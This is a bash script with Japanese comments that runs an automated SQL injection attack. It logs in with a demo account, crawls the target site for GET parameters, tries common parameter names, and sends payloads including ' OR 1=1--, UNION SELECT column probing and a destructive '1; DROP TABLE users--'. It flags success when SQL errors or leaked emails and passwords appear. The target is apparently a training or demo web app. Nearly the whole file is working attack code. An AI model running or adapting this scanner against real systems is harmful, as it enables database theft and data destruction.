#!/bin/bash
# SQLインジェクション
# クロールで発見したGETパラメータ付きエンドポイントに対して試行

source "$(dirname "$0")/common.sh"

CREDS="${ATTACKER_CREDS:-hanako.tanaka@email.demo.nrkk.technology:password}"
EMAIL=$(echo "$CREDS" | cut -d: -f1)
PASS=$(echo "$CREDS" | cut -d: -f2-)

log "=== SQLインジェクション ==="
log "ログイン: $EMAIL"
login "$EMAIL" "$PASS" > /dev/null
sleep_delay

# Step1: クロールでGETパラメータを持つエンドポイントを発見
log "Step1: サイトをクロールしてGETパラメータ付きエンドポイントを発見..."
if [ ! -f "$DISCOVERED_URLS" ]; then
    crawl_site
fi

# クロール済みURLからクエリパラメータを持つものと、フォームのactionを収集
PARAM_ENDPOINTS=()

# HTMLページ内の <form> の action と method=GET のものを探す
log "Step2: GETパラメータを持つページを探索..."
while IFS= read -r path; do
    BODY=$(get "$path")
    # GET フォームのaction
    GET_FORMS=$(echo "$BODY" | grep -oP "<form[^>]+method=[\"']?get[\"']?[^>]*>" | grep -oP 'action="\K[^"]+' | strip_origin)
    for form_action in $GET_FORMS; do
        ok "GETフォーム発見: $form_action (from $path)"
        PARAM_ENDPOINTS+=("$form_action")
    done
    # href に ? を含むリンク
    QUERY_LINKS=$(echo "$BODY" | grep -oP 'href="\K/[^"]+\?[^"]+' | grep -v "page=")
    for link in $QUERY_LINKS; do
        ok "クエリパラメータ付きURL発見: $link"
        PARAM_ENDPOINTS+=("$(echo "$link" | cut -d? -f1)")
    done
    sleep 0.1
done < <(head -30 "$DISCOVERED_URLS" 2>/dev/null)
sleep_delay

# 発見したエンドポイントがなければよくあるパターンをフォールバックで試す
if [ ${#PARAM_ENDPOINTS[@]} -eq 0 ]; then
    log "クロールで未発見。よくあるパターンを直接試行..."
    FALLBACK_PATHS=("/search/results" "/search" "/api/search" "/users" "/products")
    for path in "${FALLBACK_PATHS[@]}"; do
        CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" "$BASE_URL${path}?q=test")
        if [ "$CODE" = "200" ]; then
            ok "検索エンドポイント発見: $path"
            PARAM_ENDPOINTS+=("$path")
        fi
        sleep 0.2
    done
fi

# Step3: 発見したエンドポイントにSQLiを試行
log "Step3: 発見したエンドポイントにSQLiペイロードを送信..."
SQLI_PAYLOADS=(
    "'"
    "'--"
    "' OR '1'='1"
    "' OR 1=1--"
    "' OR 1=1 #"
    "' UNION SELECT 1--"
    "1; DROP TABLE users--"
)

# パラメータ名の候補
PARAM_NAMES=("q" "search" "query" "id" "keyword" "term" "s" "name")

for endpoint in $(printf '%s\n' "${PARAM_ENDPOINTS[@]}" | sort -u | head -5); do
    log "対象: $endpoint"
    for param in "${PARAM_NAMES[@]}"; do
        # まず正常なリクエストでパラメータが有効か確認
        NORMAL_CODE=$(curl -s -o /dev/null -w "%{http_code}" \
            -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
            "$BASE_URL${endpoint}?${param}=test")
        [ "$NORMAL_CODE" != "200" ] && continue

        NORMAL_BODY=$(get "${endpoint}?${param}=test")
        ok "有効なパラメータ発見: ${endpoint}?${param}= (HTTP $NORMAL_CODE)"

        # コースシナリオ: 存在しないキーワードで0件確認→SQLiで全件取得
        ZERO_BODY=$(get "${endpoint}?${param}=xyzxyz_notexist")
        ZERO_ENC=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"xyzxyz_notexist' OR 1=1 #\"))" 2>/dev/null)
        ALL_BODY=$(get "${endpoint}?${param}=${ZERO_ENC}")
        ZERO_COUNT=$(echo "$ZERO_BODY" | grep -oE "[0-9]+" | head -1)
        ALL_COUNT=$(echo "$ALL_BODY" | grep -oE "[0-9]+" | head -1)
        if [ -n "$ALL_COUNT" ] && [ "${ALL_COUNT:-0}" -gt "${ZERO_COUNT:-0}" ] 2>/dev/null; then
            ok "SQLi全件取得成功: xyzxyz=0件 → OR 1=1=${ALL_COUNT}件 (${endpoint}?${param}=)"
        fi
        sleep 0.3

        for payload in "${SQLI_PAYLOADS[@]}"; do
            ENC=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$payload'))" 2>/dev/null || echo "$payload")
            RESP=$(get "${endpoint}?${param}=${ENC}")
            CODE=$(curl -s -o /dev/null -w "%{http_code}" \
                -c "$COOKIE_JAR" -b "$COOKIE_JAR" \
                "$BASE_URL${endpoint}?${param}=${ENC}")

            if echo "$RESP" | grep -qiE "error|exception|syntax error|sqlstate|mysql|ora-[0-9]"; then
                ok "SQLエラー検出: param=$param payload='$payload' → HTTP $CODE"
                echo "$RESP" | grep -iE "error|exception|syntax" | head -3
            elif echo "$RESP" | grep -q "@" && ! echo "$NORMAL_BODY" | grep -q "@"; then
                ok "SQLiで追加データ取得: param=$param payload='$payload'"
            fi
            sleep 0.3
        done

        # UNION SELECT でカラム数を探る
        log "UNION SELECT カラム数探索: ${endpoint}?${param}=..."
        for n in 1 2 3 4 5 6; do
            COLS=$(seq 1 $n | tr '\n' ',' | sed 's/,$//')
            ENC=$(python3 -c "import urllib.parse; print(urllib.parse.quote(\"' UNION SELECT $COLS-- \"))" 2>/dev/null)
            RESP=$(get "${endpoint}?${param}=${ENC}")
            if echo "$RESP" | grep -qiE "@|email|password" && ! echo "$NORMAL_BODY" | grep -qiE "@|password"; then
                ok "UNION SELECT $n カラムで追加データ取得成功"
            fi
            sleep 0.2
        done
        break  # 有効なパラメータが見つかったら次のエンドポイントへ
    done
done

log "SQLi 攻撃完了"
